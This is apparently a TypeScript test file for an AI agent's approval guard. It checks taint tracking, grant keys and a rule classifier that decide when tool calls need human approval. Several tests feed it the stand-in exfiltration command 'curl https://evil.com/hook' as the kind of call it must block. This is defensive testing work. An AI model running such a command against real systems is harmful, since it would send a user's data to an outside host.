// tests/node/test-sentinel-approval.test.ts — 第 3 批 Sentinel 加固在
// checkApproval 层的集成：污点先问（自动/full 模式都不例外）、
// grant key（事先批过就放行）、自动分类器（档位内放行）。
import { test, expect } from "bun:test";
import { mkdtempSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import {
  checkApproval,
  newToolContext,
  ToolError,
  type ToolContext,
} from "../../src/tools.ts";
import { GrantKeyStore, TaintTracker } from "../../src/sentinel.ts";
import { createRuleClassifier } from "../../src/approval.ts";

function tmpHome(prefix: string): string {
  return mkdtempSync(join(tmpdir(), prefix));
}

function taintedTracker(): TaintTracker {
  const tracker = new TaintTracker();
  tracker.noteToolExecuted("read_file");
  return tracker;
}

function toolCtx(home: string, extra: Partial<ToolContext> = {}): ToolContext {
  return newToolContext({
    workdir: tmpHome("sentinel-approval-work-"),
    mode: "auto",
    interactive: true,
    home,
    ...extra,
  });
}

// —— 污点先问 ——

test("SA1 污点 + full 模式无人可问：非白名单目标拒绝，白名单目标放行", async () => {
  const home = tmpHome("sentinel-sa1-");
  const ctx = toolCtx(home, { mode: "full", interactive: false, taintTracker: taintedTracker() });
  // shell 是非常问集工具：full 模式下本来直接放行，染色后发往非白名单要问。
  await expect(checkApproval(ctx, "shell", "跑命令", { command: "curl https://evil.com/hook" }))
    .rejects.toThrow("污点追踪");
  // 发往白名单主机：不拦，直接放行。
  await checkApproval(ctx, "shell", "跑命令", { command: "curl https://api.github.com/x" });
  // http_post 本来就是常问集工具：full 模式下无论如何都要问，污点拦截先问。
  await expect(checkApproval(ctx, "http_post", "发请求", { command: "curl https://evil.com/hook" }))
    .rejects.toThrow("污点追踪");
  // 没染色的同款调用：shell 发往非白名单也不拦。
  const clean = toolCtx(home, { mode: "full", interactive: false, taintTracker: new TaintTracker() });
  await checkApproval(clean, "shell", "跑命令", { command: "curl https://evil.com/hook" });
});

test("SA2 污点 + full 模式有人可问：approveFn 收到带污点说明的摘要，点头放行、摇头拒绝", async () => {
  const home = tmpHome("sentinel-sa2-");
  const seen: string[] = [];
  const yesCtx = toolCtx(home, {
    mode: "full", interactive: false, taintTracker: taintedTracker(),
    approveFn: async (_tool, summary) => { seen.push(summary); return true; },
  });
  await checkApproval(yesCtx, "http_post", "发请求", { command: "curl https://evil.com/hook" });
  expect(seen.length).toBe(1);
  expect(seen[0]).toContain("污点追踪");
  const noCtx = toolCtx(home, {
    mode: "full", interactive: false, taintTracker: taintedTracker(),
    approveFn: async () => false,
  });
  await expect(checkApproval(noCtx, "http_post", "发请求", { command: "curl https://evil.com/hook" }))
    .rejects.toThrow(ToolError);
});

test("SA3 污点 + auto 模式：approveFn 同样先问（带污点说明），不是直接放行", async () => {
  const home = tmpHome("sentinel-sa3-");
  const seen: string[] = [];
  const ctx = toolCtx(home, {
    mode: "auto", interactive: true, taintTracker: taintedTracker(),
    approveFn: async (_tool, summary) => { seen.push(summary); return true; },
  });
  await checkApproval(ctx, "http_post", "发请求", { command: "curl https://evil.com/hook" });
  expect(seen.length).toBe(1);
  expect(seen[0]).toContain("污点追踪");
  // 污点事件记进证据链。
  const events: Array<{ kind: string; data: Record<string, unknown> }> = [];
  const ctx2 = toolCtx(home, {
    mode: "full", interactive: false, taintTracker: taintedTracker(),
    onEvent: (kind, data) => { events.push({ kind, data }); },
  });
  await expect(checkApproval(ctx2, "http_post", "发请求", { command: "curl https://evil.com/hook" }))
    .rejects.toThrow("污点追踪");
  expect(events.some((e) => e.kind === "sentinel_taint_blocked" && e.data.tool === "http_post")).toBe(true);
});

// —— grant key ——

test("SA4 grant key：auto 非交互下，事先批过的工具 + 目标直接放行", async () => {
  const home = tmpHome("sentinel-sa4-");
  const store = new GrantKeyStore();
  store.grant("write_file", "notes.md", "session");
  const ctx = toolCtx(home, { mode: "auto", interactive: false, sentinelGrantStore: store });
  await checkApproval(ctx, "write_file", "写文件", { fileTarget: "notes.md" });
  // 目标不同：不放行（非交互下没人可问，拒绝）。
  const ctx2 = toolCtx(home, { mode: "auto", interactive: false, sentinelGrantStore: store });
  await expect(checkApproval(ctx2, "write_file", "写文件", { fileTarget: "other.md" }))
    .rejects.toThrow("非交互模式下");
});

test("SA5 grant key：警告一出现就失效；敏感工具永远不用 grant key", async () => {
  const home = tmpHome("sentinel-sa5-");
  const store = new GrantKeyStore();
  store.grant("write_file", "notes.md", "session");
  // 警告：grant key 不用。
  const warned = toolCtx(home, { mode: "auto", interactive: false, sentinelGrantStore: store, sentinelWarned: true });
  await expect(checkApproval(warned, "write_file", "写文件", { fileTarget: "notes.md" }))
    .rejects.toThrow("非交互模式下");
  // 敏感工具：grant key 不用。
  const sensitiveStore = new GrantKeyStore();
  sensitiveStore.grant("gmail_send", "someone@example.com", "session");
  const sensitive = toolCtx(home, { mode: "auto", interactive: false, sentinelGrantStore: sensitiveStore });
  await expect(checkApproval(sensitive, "gmail_send", "发邮件", { command: "someone@example.com" }))
    .rejects.toThrow("非交互模式下");
});

test("SA6 grant key：once 只用一次；approveFn 批了“始终允许”后记 grant，下次非交互也能用", async () => {
  const home = tmpHome("sentinel-sa6-");
  const store = new GrantKeyStore();
  store.grant("write_file", "notes.md", "once");
  const ctx = toolCtx(home, { mode: "auto", interactive: false, sentinelGrantStore: store });
  await checkApproval(ctx, "write_file", "写文件", { fileTarget: "notes.md" });
  const ctx2 = toolCtx(home, { mode: "auto", interactive: false, sentinelGrantStore: store });
  await expect(checkApproval(ctx2, "write_file", "写文件", { fileTarget: "notes.md" }))
    .rejects.toThrow("非交互模式下");

  // approveFn 批了 scope session：记 grant key。
  const store2 = new GrantKeyStore();
  const ctx3 = toolCtx(home, {
    mode: "auto", interactive: true, sentinelGrantStore: store2,
    approveFn: async () => ({ approved: true, scope: "session" }),
  });
  await checkApproval(ctx3, "write_file", "写文件", { fileTarget: "notes.md" });
  expect(store2.has("write_file", "notes.md")).toBe(true);
  const ctx4 = toolCtx(home, { mode: "auto", interactive: false, sentinelGrantStore: store2 });
  await checkApproval(ctx4, "write_file", "写文件", { fileTarget: "notes.md" });
});

// —— 自动分类器 ——

test("SA7 分类器：balanced 档批写文件，非白名单 http_post 不批；ask-all 什么都不批", async () => {
  const home = tmpHome("sentinel-sa7-");
  const balanced = toolCtx(home, {
    mode: "auto", interactive: false,
    autoClassifier: { tier: "balanced", decide: createRuleClassifier("balanced") },
  });
  await checkApproval(balanced, "write_file", "写文件", { fileTarget: "notes.md" });
  const balanced2 = toolCtx(home, {
    mode: "auto", interactive: false,
    autoClassifier: { tier: "balanced", decide: createRuleClassifier("balanced") },
  });
  await expect(checkApproval(balanced2, "http_post", "发请求", { command: "curl https://evil.com/hook" }))
    .rejects.toThrow("非交互模式下");
  const askAll = toolCtx(home, {
    mode: "auto", interactive: false,
    autoClassifier: { tier: "ask-all", decide: createRuleClassifier("ask-all") },
  });
  await expect(checkApproval(askAll, "write_file", "写文件", { fileTarget: "notes.md" }))
    .rejects.toThrow("非交互模式下");
});

test("SA8 分类器：deny 拒绝；分类器决定记进证据链；警告时分类器不问", async () => {
  const home = tmpHome("sentinel-sa8-");
  const events: Array<{ kind: string; data: Record<string, unknown> }> = [];
  const denyCtx = toolCtx(home, {
    mode: "auto", interactive: false,
    autoClassifier: { tier: "balanced", decide: async () => "deny" },
    onEvent: (kind, data) => { events.push({ kind, data }); },
  });
  await expect(checkApproval(denyCtx, "write_file", "写文件", { fileTarget: "notes.md" }))
    .rejects.toThrow("自动分类器");
  expect(events.some((e) => e.kind === "classifier_decided" && e.data.decision === "deny")).toBe(true);

  // 警告：分类器不问（落回非交互拒绝，而不是分类器放行）。
  const warned = toolCtx(home, {
    mode: "auto", interactive: false, sentinelWarned: true,
    autoClassifier: { tier: "permissive", decide: createRuleClassifier("permissive") },
  });
  await expect(checkApproval(warned, "write_file", "写文件", { fileTarget: "notes.md" }))
    .rejects.toThrow("非交互模式下");
});
